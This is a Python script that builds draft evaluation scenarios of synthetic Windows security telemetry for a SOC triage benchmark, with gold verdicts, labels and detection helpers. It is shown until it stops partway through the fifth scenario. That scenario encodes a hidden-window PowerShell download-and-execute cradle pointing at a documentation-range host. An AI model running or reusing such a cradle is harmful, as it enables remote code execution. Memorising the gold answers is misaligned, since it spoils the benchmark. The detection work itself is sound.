"""Builds the five E2 scenario DRAFTS, revision v1, for independent review (NOT held-out data until reviewed and frozen).

v0 (build_drafts.py -> qwen_roles_drafts_v0.json) is kept unchanged as the historical record.
Authored by the AI assistant, 2026-11-28. Never used for prompt, taxonomy or aggregation tuning.

    python evaluation/scenarios/drafts_for_review/build_drafts_v1.py           # build; refuses to overwrite a different file
    python evaluation/scenarios/drafts_for_review/build_drafts_v1.py --check   # rebuild in memory, verify the file is identical
    python evaluation/scenarios/drafts_for_review/build_drafts_v1.py --force   # overwrite deliberately (records a new hash)

Integrity checks (the build fails on any violation):
  * every event validates against aegis.security.schemas.NormalizedEvent, carries NO keys outside the schema (pydantic would
    otherwise drop them silently) and survives a validate -> dump round trip unchanged;
  * event uids are unique, prefixed by the scenario's dataset, and every event belongs to exactly one telemetry group or
    context record (a partition); every evidence reference resolves to an event of the SAME scenario;
  * the deterministic facts each justification relies on (decoding, command features, red flags, thresholds, TI quality
    inputs, change-record applicability) are recomputed from the events and asserted;
  * the output is deterministic (no clock/random input); the file is never overwritten silently.
The fact checks below are draft-validation helpers mirroring the proposed policy AGG-1.0; they are NOT the frozen
aggregation implementation (that is written and unit-tested only after approval).
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import ipaddress
import json
import sys
from datetime import datetime, timedelta
from pathlib import Path, PureWindowsPath

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))

from aegis.security.process_analysis import command_features, decode_encoded_command  # noqa: E402
from aegis.security.schemas import NormalizedEvent  # noqa: E402

OUT = Path(__file__).with_name("qwen_roles_drafts_v1.json")
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CCM = r"C:\Windows\CCM\CcmExec.exe"
FIELDS = set(NormalizedEvent.model_fields)

# Scenario address convention: RFC 5737 documentation ranges (192.0.2/24, 198.51.100/24, 203.0.113/24) stand in for PUBLIC
# internet addresses. NOTE: Python's ipaddress.is_private returns True for these ranges, so the policy defines "public"
# explicitly instead of using is_private (the existing reviewer heuristic uses is_private - a D0 caveat, see design doc).
NON_PUBLIC = [ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8",
                                                 "169.254.0.0/16", "::1/128", "fc00::/7", "fe80::/10")]
USER_WRITABLE = ("\\users\\public\\", "\\appdata\\", "\\temp\\", "\\programdata\\")
SCRIPT_OR_EXE = (".ps1", ".exe", ".dll", ".bat", ".cmd", ".vbs", ".js", ".hta", ".scr")
MGMT_AGENTS = {"ccmexec.exe": "SCCM", "intunemanagementextension.exe": "Intune"}


def is_public(ip: str) -> bool:
    a = ipaddress.ip_address(ip)
    return not any(a in n for n in NON_PUBLIC)


def b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def ts(s: str) -> datetime:
    return datetime.fromisoformat(s.replace("Z", "+00:00"))


def ev(ds: str, n: int, t: str, **kw) -> dict:
    e = {"event_uid": f"{ds}:{n}", "dataset": ds, "record_ref": f"{ds}.jsonl#{n}", "timestamp": t, **kw}
    extra = set(e) - FIELDS
    assert not extra, f"{e['event_uid']}: keys outside NormalizedEvent would be dropped silently: {extra}"
    m = NormalizedEvent.model_validate(e)
    back = m.model_dump(mode="json", exclude_unset=True)
    back["timestamp"] = t if m.timestamp and ts(t) == m.timestamp else back.get("timestamp")
    assert back == e, f"{e['event_uid']}: schema round trip altered the event: {back} != {e}"
    return e


# ---------------------------------------------------------------- deterministic fact helpers (draft validation only)
def by_uid(evs):
    return {e["event_uid"]: e for e in evs}


def proc_key(e):
    return (e.get("hostname"), e.get("process_id"))


def red_flags(evs, endpoint_refs=()):
    """RF1-RF6 of AGG-1.0, per event uid. Contextual features (ExecutionPolicy Bypass, -NoProfile) are NOT red flags."""
    out, cmd_of = {}, {}
    for e in evs:
        if e.get("category") == "process_creation" and e.get("command_line"):
            cmd_of[proc_key(e)] = command_features(e["command_line"])
    for e in evs:
        rf = []
        f = command_features(e.get("command_line")) if e.get("command_line") else None
        if f and f.download_cradle:
            rf.append("RF1_download_cradle")
        if f and f.hidden_window:
            rf.append("RF2_hidden_window")
        if e.get("parent_process") and PureWindowsPath(e["parent_process"]).name.lower() in {
                "winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe"} and \
                PureWindowsPath(e.get("process_name") or "").name.lower() in {"powershell.exe", "cmd.exe", "wscript.exe",
                                                                              "cscript.exe", "mshta.exe"}:
            rf.append("RF3_office_parent_of_interpreter")
        if e.get("category") == "network_connection" and e.get("dest_ip") and is_public(e["dest_ip"]):
            pf = cmd_of.get(proc_key(e))
            if pf and (pf.encoded_command or pf.download_cradle):
                rf.append("RF4_public_destination_after_encoded_or_download_command")
        tgt = str((e.get("metadata") or {}).get("TargetFilename", "")).lower()
        if e.get("category") == "file_creation" and tgt.endswith(SCRIPT_OR_EXE) and any(u in tgt for u in USER_WRITABLE):
            rf.append("RF5_script_or_executable_written_to_user_writable_path")
        if e.get("category") == "network_connection" and e.get("dest_ip"):
            for ref in endpoint_refs:
                if PureWindowsPath(e.get("process_name") or "").name.lower() == ref["metadata"]["process"] and \
                        e["dest_ip"] not in ref["metadata"]["endpoints"]:
                    rf.append("RF6_destination_outside_documented_endpoint_list")
        if rf:
            out[e["event_uid"]] = rf
    return out


def change_applies(change, e):
    """Approved, host in scope, time in window. Returns (applies, reasons)."""
    m = change["metadata"]
    checks = {"approved": m["status"] == "approved", "host_in_scope": e["hostname"] in m["scope_hosts"],
              "in_window": ts(m["window_start"]) <= ts(e["timestamp"]) <= ts(m["window_end"])}
    return all(checks.values()), checks


def ti_quality(ti, observed):
    """TI quality tier of AGG-1.0 (high|medium|low) from exactness, relevance, freshness, confidence, reliability, sharing."""
    m = ti["metadata"]
    exact = m["match_type"] == "exact" and m["indicator"] == observed["dest_ip"]
    relevant = m["matched_on"] == "observed_connection" and observed["dest_ip"] == ti["dest_ip"]
    age = (ts(observed["timestamp"]) - ts(m["last_seen"] + "T00:00:00Z")).days
    shared = m["shared_infrastructure"]
    if exact and relevant and age <= 30 and m["confidence"] == "high" and m["source_reliability"] in {
            "vetted_commercial", "isac", "internal"} and shared is False:
        return "high", age
    if exact and relevant and age <= 90 and m["confidence"] in {"medium", "high"} and shared is not True:
        return "medium", age
    return "low", age


S = []

# 1 ------------------------------------------------------------------ brute force + success
ds = "draft01_bruteforce_success"
evs = [ev(ds, i + 1, f"2026-03-14T02:{10 + (i * 10) // 60:02d}:{(i * 10) % 60:02d}Z", event_id=4625, hostname="srv07",
          username="backupadmin", source_ip="203.0.113.88", provider="Microsoft-Windows-Security-Auditing", channel="Security",
          category="auth_failure", metadata={"LogonType": 10, "Status": "0xC000006D", "SubStatus": "0xC000006A",
                                             "WorkstationName": "KALI-01"}) for i in range(12)]
evs.append(ev(ds, 13, "2026-03-14T02:13:40Z", event_id=4624, hostname="srv07", username="backupadmin", source_ip="203.0.113.88",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="auth_success",
              metadata={"LogonType": 10, "TargetLogonId": "0x3E7A12", "WorkstationName": "KALI-01"}))
evs.append(ev(ds, 14, "2026-03-14T02:13:41Z", event_id=4672, hostname="srv07", username="backupadmin",
              provider="Microsoft-Windows-Security-Auditing", channel="Security", category="privilege_assigned",
              metadata={"SubjectLogonId": "0x3E7A12", "PrivilegeList": "SeDebugPrivilege SeBackupPrivilege"}))
U = by_uid(evs)
fails = [e for e in evs if e["category"] == "auth_failure"]
assert len(fails) == 12 and ts(fails[-1]["timestamp"]) - ts(fails[0]["timestamp"]) <= timedelta(minutes=10)
assert len({(e["username"], e["source_ip"]) for e in fails}) == 1 and is_public("203.0.113.88")
assert all(e["metadata"]["SubStatus"] == "0xC000006A" for e in fails)          # wrong password for an EXISTING account
assert timedelta(0) < ts(U[f"{ds}:13"]["timestamp"]) - ts(fails[-1]["timestamp"]) <= timedelta(minutes=30)
assert U[f"{ds}:14"]["metadata"]["SubjectLogonId"] == U[f"{ds}:13"]["metadata"]["TargetLogonId"]
assert not red_flags(evs)
S.append({
    "draft_id": ds, "title": "External password guessing against an RDP-exposed server, then a successful privileged logon",
    "gold": {"verdict": "malicious", "compromise_assessment": "probable", "triage_priority": "critical"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [e["event_uid"] for e in fails],
         "summary": "12x 4625 (SubStatus 0xC000006A: wrong password, account exists) for backupadmin from 203.0.113.88, RDP, 110 s",
         "expected_labels": ["brute_force_authentication"], "acceptable_labels": ["brute_force_authentication"]},
        {"group": "G2", "event_uids": [f"{ds}:13"], "summary": "4624 RDP logon success, same account and source (classified alone)",
         "expected_labels": ["insufficient_information"],
         "acceptable_labels": ["insufficient_information", "normal_user_activity", "brute_force_authentication", "unknown_behaviour"],
         "incorrect_labels_note": ("in C1 the group is classified without the failures, so a lone success is not labellable as "
                                   "brute force; the success/compromise outcome is established by deterministic correlation "
                                   "(P1S), not by this label. normal_user_activity is accepted for the group but carries no "
                                   "weight: benign evidence comes only from deterministic context.")},
        {"group": "G3", "event_uids": [f"{ds}:14"], "summary": "4672 special privileges assigned to that logon session (same logon id)",
         "expected_labels": ["insufficient_information"],
         "acceptable_labels": ["insufficient_information", "unknown_behaviour", "normal_user_activity"],
         "incorrect_labels_note": "account_privilege_change is wrong: 4672 records the privileges of an admin logon, not a change"}],
    "context_records": [],
    "expected_indicators": [
        {"id": "P1", "tier": "correlated_pattern", "anchor": "G1 labelled brute_force_authentication",
         "facts": "12 failures, one account + one public source, <= 10 min (threshold >= 10)"},
        {"id": "P1S", "tier": "correlated_pattern", "facts": "P1 + 4624 same account + source 3 min 50 s after the last failure (<= 30 min)"}],
    "expected_red_flags": {},
    "aggregation_path": "AGG-1.0: P1S established (anchor label on G1) -> no applicable benign context -> V1 malicious; "
                        "compromise_assessment = probable (P1S); TRIAGE-1.0 T1 critical (P1S).",
    "evidence_for_gold": [
        {"claim": "sustained password guessing against one existing account from one external source",
         "refs": [e["event_uid"] for e in fails], "check": "count=12, span 110 s, SubStatus 0xC000006A, source public (RFC 5737 stand-in)"},
        {"claim": "the guessing source then authenticated successfully", "refs": [f"{ds}:13"],
         "check": "same account + source + LogonType 10, 230 s after the last failure"},
        {"claim": "the resulting session is privileged", "refs": [f"{ds}:14"], "check": "SubjectLogonId == TargetLogonId 0x3E7A12"}],
    "evidence_against_gold": [
        "no post-logon activity is observed, so the compromise is PROBABLE, not CONFIRMED",
        "the legitimate owner could have logged on from the same address (e.g. shared NAT) right after a misconfigured client "
        "failed 12 times; the WorkstationName 'KALI-01' and the external source make this unlikely but it is not excluded"],
    "attempted_vs_successful": {
        "attempted": "G1 alone (no 4624) -> P1 -> verdict malicious, compromise_assessment attempted, triage medium",
        "probable": "G1 + a 4624 from the same source/account within 30 min (this draft) -> P1S -> probable, triage critical",
        "confirmed": "requires post-logon actions linked to logon id 0x3E7A12 (not present) -> not claimed"},
    "what_would_change_the_verdict": [
        "an approved change/pen-test record covering srv07, this source and time -> conflicting (benign context applies)",
        "fewer than 10 failures or a private source with a single account -> P1 not met -> insufficient_evidence"],
    "label_sensitivity": "SENSITIVE: without brute_force_authentication on G1 no pattern is anchored -> insufficient_evidence.",
    "unresolved_ambiguity": ["whether an ATTEMPTED-only credential attack should carry the verdict 'malicious' (current policy) "
                             "or 'insufficient_evidence' with medium triage (see unresolved decisions)"],
    "open_questions_for_reviewer": ["Is 'probable' (not 'confirmed') the right compromise assessment without post-logon activity?",
                                    "Are P1 thresholds (>= 10 failures in 10 min; success within 30 min) acceptable?"],
    "changes_from_v0": ["failure timestamps made monotonic (v0 numbering and time order disagreed)",
                        "Status/SubStatus, WorkstationName and the logon-id link 4624 -> 4672 added (fields that justify the claims)",
                        "G2 expected label changed brute_force_authentication -> insufficient_information: a per-group classifier "
                        "cannot see the failures; success is now a deterministic correlation (P1S)",
                        "gold now separates verdict, compromise_assessment (probable) and triage priority"],
    "events": evs})

# 2 ------------------------------------------------------------------ approved SCCM admin activity (benign)
ds = "draft02_sccm_approved"
cmd2 = "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand " + b64ps("Get-CimInstance Win32_Product | Select-Object Name,Version")
evs = [
    ev(ds, 1, "2026-03-16T09:00:00Z", hostname="adm05", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2291", "status": "approved", "window_start": "2026-03-16T08:00:00Z",
                 "window_end": "2026-03-16T12:00:00Z", "scope_hosts": ["adm05"], "mechanism": "SCCM",
                 "description": "SCCM software inventory run"}),
    ev(ds, 2, "2026-03-16T09:14:03Z", event_id=1, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=7120,
       parent_process=CCM, parent_process_id=2304, command_line=cmd2, provider="Microsoft-Windows-Sysmon", category="process_creation"),
    ev(ds, 3, "2026-03-16T09:14:05Z", event_id=3, hostname="adm05", username="NT AUTHORITY\\SYSTEM", process_name=CCM, process_id=2304,
       dest_ip="10.20.0.5", dest_port=443, provider="Microsoft-Windows-Sysmon", category="network_connection",
       metadata={"dest_hostname": "sccm01.corp.example"}),
]
U = by_uid(evs)
f2 = command_features(cmd2)
assert f2.encoded_command and f2.exec_policy_bypass and f2.no_profile and not f2.download_cradle and not f2.hidden_window
assert decode_encoded_command(cmd2) == "Get-CimInstance Win32_Product | Select-Object Name,Version"
assert not red_flags(evs), "ExecutionPolicy Bypass / NoProfile must not produce a red flag"
assert change_applies(U[f"{ds}:1"], U[f"{ds}:2"])[0] and MGMT_AGENTS[PureWindowsPath(CCM).name.lower()] == U[f"{ds}:1"]["metadata"]["mechanism"]
assert not any(is_public(e["dest_ip"]) for e in evs if e.get("dest_ip"))
S.append({
    "draft_id": ds, "title": "Approved SCCM inventory script (encoded PowerShell with ExecutionPolicy Bypass under CcmExec)",
    "gold": {"verdict": "benign", "compromise_assessment": "none_observed", "triage_priority": "low"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"],
         "summary": "CcmExec -> powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand (decodes to Get-CimInstance Win32_Product)",
         "expected_labels": ["obfuscated_command"],
         "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "sanctioned_admin_activity"],
         "incorrect_labels_note": "ingress_tool_transfer / credential_dumping are wrong (no download, no credential access)"},
        {"group": "G2", "event_uids": [f"{ds}:3"], "summary": "CcmExec -> internal SCCM server 10.20.0.5:443",
         "expected_labels": ["sanctioned_admin_activity"],
         "acceptable_labels": ["sanctioned_admin_activity", "trusted_signed_software", "normal_user_activity", "unknown_behaviour"]}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
                         "facts": "approved CHG-2291, adm05 in scope, 08:00-12:00 covers 09:14, mechanism SCCM"}],
    "expected_indicators": [{"id": "U-obfuscated_command", "tier": "suspicious", "group": "G1", "explained_by": "X1 (E1-E4 all hold)"}],
    "expected_red_flags": {},
    "contextual_features_not_red_flags": {f"{ds}:2": ["exec_policy_bypass", "no_profile", "encoded_command (suspicious, explainable)"]},
    "aggregation_path": "AGG-1.0: G1 suspicious label explained (E1 approved change covers host/time, E2 CcmExec = declared "
                        "mechanism, E3 no red flag on PID 7120, E4 no public destination) -> no unexplained indicator, no red "
                        "flag, applicable benign context -> V3 benign; TRIAGE-1.0 T4 low. If G1 is labelled "
                        "sanctioned_admin_activity the label carries no weight and the result is the same.",
    "evidence_for_gold": [
        {"claim": "the activity is covered by an approved change for this host and time", "refs": [f"{ds}:1", f"{ds}:2"], "check": "E1"},
        {"claim": "launched by the SCCM client named as the change mechanism", "refs": [f"{ds}:2"], "check": "parent CcmExec.exe"},
        {"claim": "decoded payload is a read-only inventory query", "refs": [f"{ds}:2"], "check": "decode == Get-CimInstance Win32_Product ..."},
        {"claim": "no download, hidden window, public destination or user-writable write", "refs": [f"{ds}:2", f"{ds}:3"], "check": "RF1-RF6 empty"}],
    "evidence_against_gold": ["encoded PowerShell with ExecutionPolicy Bypass is also common in attacks; it is benign here only "
                              "because every explanation condition holds",
                              "Win32_Product enumeration triggers MSI self-repair on some hosts (an operational, not security, concern)"],
    "execution_policy_bypass_decision": ("NOT a red flag and NOT an indicator: Microsoft documents PowerShell execution policy as "
                                         "a safety feature, not a security boundary, and management tooling (SCCM, Intune) "
                                         "routinely passes -ExecutionPolicy Bypass. It is recorded as a contextual feature only."),
    "what_would_change_the_verdict": ["a public destination from PID 7120, a cradle in the decoded text or a hidden window -> "
                                      "explanation blocked (E3/E4) -> insufficient_evidence or conflicting",
                                      "change not approved / host out of scope / outside window -> insufficient_evidence"],
    "label_sensitivity": ("SENSITIVE (benign vs insufficient only): every supported malicious-indicative label is suspicious-tier "
                          "and explained, so no label can produce malicious/conflicting; but if BOTH groups receive only "
                          "non-committal labels, the characterisation condition V3(e) fails -> insufficient_evidence."),
    "unresolved_ambiguity": ["whether a change record is realistic as a normalized event or should be external context (kept as a context record)"],
    "open_questions_for_reviewer": ["Do you accept that ExecutionPolicy Bypass is a contextual feature only?"],
    "changes_from_v0": ["change record moved from a classified group to a deterministic context record (no model call)",
                        "structured 'mechanism' field added to the change record so E2 is checkable",
                        "G1 expected label obfuscated_command (the honest description); sanctioned_admin_activity stays acceptable",
                        "ExecutionPolicy Bypass decision documented and asserted to produce no red flag"],
    "events": evs})

# 3 ------------------------------------------------------------------ suspicious PowerShell, insufficient evidence
ds = "draft03_ps_insufficient"
full = b64ps("$s='" + "A" * 60 + "'; Write-Output $s")
cmd3 = "powershell.exe -NoProfile -EncodedCommand " + full[:57]   # truncated by the log pipeline (odd UTF-16 length)
evs = [
    ev(ds, 1, "2026-03-18T15:42:10Z", event_id=4688, hostname="ws31", username="CORP\\mlee", process_name=PS, process_id=9012,
       parent_process=r"C:\Windows\explorer.exe", parent_process_id=4410, command_line=cmd3,
       provider="Microsoft-Windows-Security-Auditing", channel="Security", category="process_creation",
       metadata={"CommandLineTruncated": True}),
    ev(ds, 2, "2026-03-18T15:42:10Z", hostname="ws31", provider="AEGIS-collector", category="telemetry_gap",
       metadata={"missing": ["network", "file", "sysmon"], "note": "legacy build; only Security 4688 is collected"}),
]
f3 = command_features(cmd3)
assert f3.encoded_command and decode_encoded_command(cmd3) is None and not f3.hidden_window and not f3.download_cradle
assert not red_flags(evs)
S.append({
    "draft_id": ds, "title": "User-launched encoded PowerShell with a truncated, undecodable payload and no other telemetry",
    "gold": {"verdict": "insufficient_evidence", "compromise_assessment": "undetermined", "triage_priority": "high"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:1"], "summary": "explorer.exe -> powershell -NoProfile -EncodedCommand <truncated, undecodable>",
         "expected_labels": ["obfuscated_command"],
         "acceptable_labels": ["obfuscated_command", "command_interpreter_execution", "insufficient_information"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported (payload unreadable, no network data); normal_user_activity is unsupported"}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:2"], "kind": "telemetry_gap",
                         "facts": "no network, file or Sysmon telemetry for ws31"}],
    "expected_indicators": [{"id": "U-obfuscated_command", "tier": "suspicious", "group": "G1", "explained_by": None}],
    "expected_red_flags": {},
    "aggregation_path": "AGG-1.0: one unexplained suspicious indicator, no second independent indicator, no red flag, no "
                        "benign context -> V4 insufficient_evidence. TRIAGE-1.0 T2 high: unexplained suspicious indicator + "
                        "visibility limitation (undecodable payload AND telemetry gap).",
    "evidence_for_gold": [
        {"claim": "an interactive user launched encoded PowerShell", "refs": [f"{ds}:1"], "check": "parent explorer.exe, -EncodedCommand"},
        {"claim": "its content cannot be established", "refs": [f"{ds}:1"], "check": "decode_encoded_command -> None; CommandLineTruncated"},
        {"claim": "follow-on activity cannot be confirmed or refuted", "refs": [f"{ds}:2"], "check": "telemetry_gap: network, file, sysmon"}],
    "evidence_against_gold": ["many SOCs would escalate encoded user-launched PowerShell immediately; that is a triage decision "
                              "(high priority here), not evidence that the activity is malicious",
                              "some legitimate tools and users launch encoded PowerShell (e.g. copied admin snippets)"],
    "verdict_vs_triage": "verdict stays insufficient_evidence (the evidence does not establish malice or benignity); "
                         "triage_priority is high so it is investigated promptly. The policy never upgrades a verdict because of triage.",
    "what_would_change_the_verdict": ["a decodable payload with a cradle, or a network connection to a public host -> second indicator -> malicious",
                                      "an approved change + management parent -> explained -> benign (if no red flag)"],
    "label_sensitivity": "INVARIANT: supported labels are suspicious-tier on one event (one indicator); unsupported labels are dropped.",
    "unresolved_ambiguity": ["whether 'high' or 'critical' triage is right for an undecodable payload on a host with no telemetry"],
    "open_questions_for_reviewer": ["Is high triage with an insufficient_evidence verdict acceptable to your SOC?"],
    "changes_from_v0": ["telemetry gap moved to a deterministic context record (no model call); structured 'missing' list added",
                        "gold adds triage_priority high and compromise_assessment undetermined; verdict unchanged"],
    "events": evs})

# 4 ------------------------------------------------------------------ conflicting admin vs network evidence
ds = "draft04_conflicting_admin_network"
agent = r"C:\Program Files\BackupVendor\bvagent.exe"
evs = [
    ev(ds, 1, "2026-03-20T01:00:00Z", hostname="srv12", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2310", "status": "approved", "window_start": "2026-03-20T00:00:00Z", "window_end": "2026-03-20T04:00:00Z",
                 "scope_hosts": ["srv12"], "mechanism": "vendor installer", "publisher": "BackupVendor Ltd",
                 "description": "Backup agent upgrade 9.3 -> 9.4"}),
    ev(ds, 2, "2026-03-20T01:05:12Z", event_id=1, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       parent_process=r"C:\Windows\System32\services.exe", parent_process_id=712, command_line=f'"{agent}" --sync --profile nightly',
       provider="Microsoft-Windows-Sysmon", category="process_creation",
       metadata={"Signed": True, "SignatureStatus": "Valid", "Publisher": "BackupVendor Ltd", "FileVersion": "9.4.0.112"}),
    ev(ds, 3, "2026-03-20T01:05:20Z", event_id=3, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       dest_ip="198.51.100.200", dest_port=8443, provider="Microsoft-Windows-Sysmon", category="network_connection"),
    ev(ds, 4, "2026-03-20T01:06:00Z", hostname="srv12", provider="ThreatIntel", category="threat_intel_match", dest_ip="198.51.100.200",
       metadata={"feed": "community-c2-list", "indicator": "198.51.100.200", "indicator_type": "ipv4", "match_type": "exact",
                 "matched_on": "observed_connection", "matched_event": f"{ds}:3", "first_seen": "2026-03-02",
                 "last_seen": "2026-03-18", "confidence": "medium", "source_reliability": "community_unverified",
                 "threat_tags": ["suspected_c2"], "shared_infrastructure": None, "sightings": 3}),
    ev(ds, 5, "2026-03-20T01:06:00Z", hostname="srv12", provider="VendorDocs", category="endpoint_reference",
       metadata={"publisher": "BackupVendor Ltd", "process": "bvagent.exe", "list_version": "2026-03-01",
                 "covers_agent_version": "9.3", "endpoints": ["203.0.113.40", "203.0.113.41"]}),
]
U = by_uid(evs)
f4 = command_features(evs[1]["command_line"])
assert not f4.encoded_command and not f4.download_cradle and not f4.hidden_window
rf4 = red_flags(evs, endpoint_refs=[U[f"{ds}:5"]])
assert rf4 == {f"{ds}:3": ["RF6_destination_outside_documented_endpoint_list"]}, rf4
tier, age = ti_quality(U[f"{ds}:4"], U[f"{ds}:3"])
assert (tier, age) == ("medium", 2), (tier, age)
assert change_applies(U[f"{ds}:1"], U[f"{ds}:2"])[0] and U[f"{ds}:2"]["metadata"]["Publisher"] == U[f"{ds}:1"]["metadata"]["publisher"]
assert U[f"{ds}:5"]["metadata"]["covers_agent_version"] != U[f"{ds}:2"]["metadata"]["FileVersion"][:3]   # list predates 9.4
S.append({
    "draft_id": ds, "title": "Signed, change-approved backup agent connects to an IP a community feed lists as suspected C2",
    "gold": {"verdict": "conflicting", "compromise_assessment": "undetermined", "triage_priority": "high"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"], "summary": "validly signed bvagent.exe 9.4 started by services.exe",
         "expected_labels": ["trusted_signed_software"], "acceptable_labels": ["trusted_signed_software", "sanctioned_admin_activity", "unknown_behaviour"]},
        {"group": "G2", "event_uids": [f"{ds}:3"], "summary": "bvagent.exe -> 198.51.100.200:8443 (public)",
         "expected_labels": ["unknown_behaviour"], "acceptable_labels": ["unknown_behaviour", "insufficient_information", "trusted_signed_software"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported (no download indicator); known_malicious_indicator is not "
                                  "derivable from the connection alone (the TI match is a separate context record)"}],
    "context_records": [
        {"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
         "facts": "approved CHG-2310, srv12 in scope, window covers 01:05, publisher BackupVendor Ltd, no endpoint list (scope unspecified)"},
        {"record": "X2", "event_uids": [f"{ds}:4"], "kind": "threat_intel_match",
         "facts": f"TI quality MEDIUM: exact IPv4 match on the observed connection; last_seen 2 days before; feed confidence "
                  f"medium; source community/unverified; shared-infrastructure status unknown"},
        {"record": "X3", "event_uids": [f"{ds}:5"], "kind": "endpoint_reference",
         "facts": "vendor endpoint list (version 2026-03-01, covers agent 9.3) does not contain 198.51.100.200; the observed agent is 9.4"}],
    "threat_intel_specification": {
        "exactness": "exact IPv4 equality with the observed dest_ip (not a CIDR, ASN or parent-domain match)",
        "relevance": "matched on an observed outbound connection of the process under investigation (event 3)",
        "freshness": "first_seen 2026-03-02, last_seen 2026-03-18 -> 2 days before the event (fresh: <= 30 days)",
        "confidence": "feed-assigned 'medium'; source reliability 'community_unverified'",
        "shared_infrastructure": "unknown (null) -> caps the tier at medium",
        "resulting_tier": "MEDIUM -> suspicious-tier indicator (needs corroboration); HIGH would need confidence high, a vetted "
                          "source and shared_infrastructure false"},
    "expected_indicators": [{"id": "U-TI-medium", "tier": "suspicious", "record": "X2", "label_free": True},
                            {"id": "RF6", "tier": "red_flag", "event": f"{ds}:3", "independent_source": "vendor documentation (X3)"}],
    "expected_red_flags": {f"{ds}:3": ["RF6_destination_outside_documented_endpoint_list"]},
    "aggregation_path": "AGG-1.0: M established by 1 suspicious indicator (TI medium, X2) + 1 independent red flag (RF6, from X3) "
                        "-> applicable benign context (approved change covering host/time with matching publisher; valid "
                        "signature) that is NOT demonstrably inapplicable (the change lists no endpoints; the endpoint list "
                        "predates the 9.4 upgrade) -> V2 conflicting; TRIAGE-1.0 T2 high (conflicting, no correlated pattern).",
    "evidence_for_gold": [
        {"claim": "credible benign context", "refs": [f"{ds}:1", f"{ds}:2"], "check": "E1 change applies; Publisher matches; SignatureStatus Valid; parent services.exe"},
        {"claim": "credible malicious-side evidence", "refs": [f"{ds}:3", f"{ds}:4", f"{ds}:5"], "check": "TI medium exact+fresh; RF6"},
        {"claim": "neither side is decisive", "refs": [f"{ds}:4", f"{ds}:5"],
         "check": "TI below high quality; endpoint list covers 9.3, observed agent is 9.4"}],
    "evidence_against_gold": ["malicious: a supply-chain compromise of the 9.4 package would look exactly like this",
                              "benign: 9.4 may simply use a new endpoint and the community listing may be a false positive"],
    "what_would_change_the_verdict": ["HIGH-quality TI (vetted feed, high confidence, not shared) -> strong indicator; still "
                                      "conflicting unless the change is demonstrably inapplicable",
                                      "a 9.4 endpoint list containing 198.51.100.200 -> no RF6, TI medium alone -> insufficient_evidence",
                                      "the change not covering srv12/time -> benign context absent -> malicious"],
    "label_sensitivity": "INVARIANT: both sides come from deterministic context (TI tier, endpoint list, change, signature); "
                         "no supported label alters the outcome. Useful for C0 and the FPR guard, not for C1-C4 differences.",
    "unresolved_ambiguity": ["whether an unknown shared-infrastructure status should cap TI at medium (current) or low",
                             "whether 'conflicting' should require BOTH sides to be established (current) or also cover "
                             "benign context + one uncorroborated suspicious indicator (currently insufficient_evidence)"],
    "open_questions_for_reviewer": ["Do the TI quality thresholds (exact, <= 30/90 days, confidence, reliability, sharing) match your practice?"],
    "changes_from_v0": ["TI record fully specified (exactness, relevance, freshness, confidence, reliability, sharing, sightings)",
                        "the v0 free-text note 'not in BackupVendor's published endpoint list' replaced by an explicit, dated "
                        "endpoint_reference record (event 5) so RF6 is deterministic; the list predates the upgrade",
                        "change record gains structured publisher/mechanism fields and the version change 9.3 -> 9.4",
                        "TI downgraded from a strong indicator (v0) to suspicious tier (MEDIUM quality); verdict unchanged, "
                        "now reached via TI + RF6 instead of TI alone"],
    "events": evs})

# 5 ------------------------------------------------------------------ apparently approved + public download cradle
ds = "draft05_approved_public_cradle"
cmd5 = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + b64ps(
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/inv.ps1')")
evs = [
    ev(ds, 1, "2026-03-22T10:00:00Z", hostname="ws44", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2335", "status": "approved", "window_start": "2026-03-22T09:00:00Z", "window_end": "2026-03-22T13:00:00Z",
                 "scope_hosts": ["ws44"], "mechanism": "SCCM", "description": "SCCM inventory script rollout"}),
    ev(ds, 2, "2026-03-22T10:21:07Z", event_id=1, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       parent_process=CCM, parent_process_id=2210, command_line=cmd5, provider="Microsoft-Windows-Sysmon", category="process_creation"),
    ev(ds, 3, "2026-03-22T10:21:09Z", event_id=3, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       dest_ip="198.51.100.23", dest_port=80, provider="Microsoft-Windows-Sysmon", category="network_connection"),
    ev(ds, 4, "2026-03-22T10:21:10Z", event_id=11, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       provider="Microsoft-Windows-Sysmon", category="file_creation", metadata={"TargetFilename": r"C:\Users\Public\inv.ps1"}),
]
U = by_uid(evs)
f5 = command_features(cmd5)
assert f5.encoded_command and f5.download_cradle and f5.hidden_window and "198.51.100.23" in (f5.decoded_text or "")
rf5 = red_flags(evs)
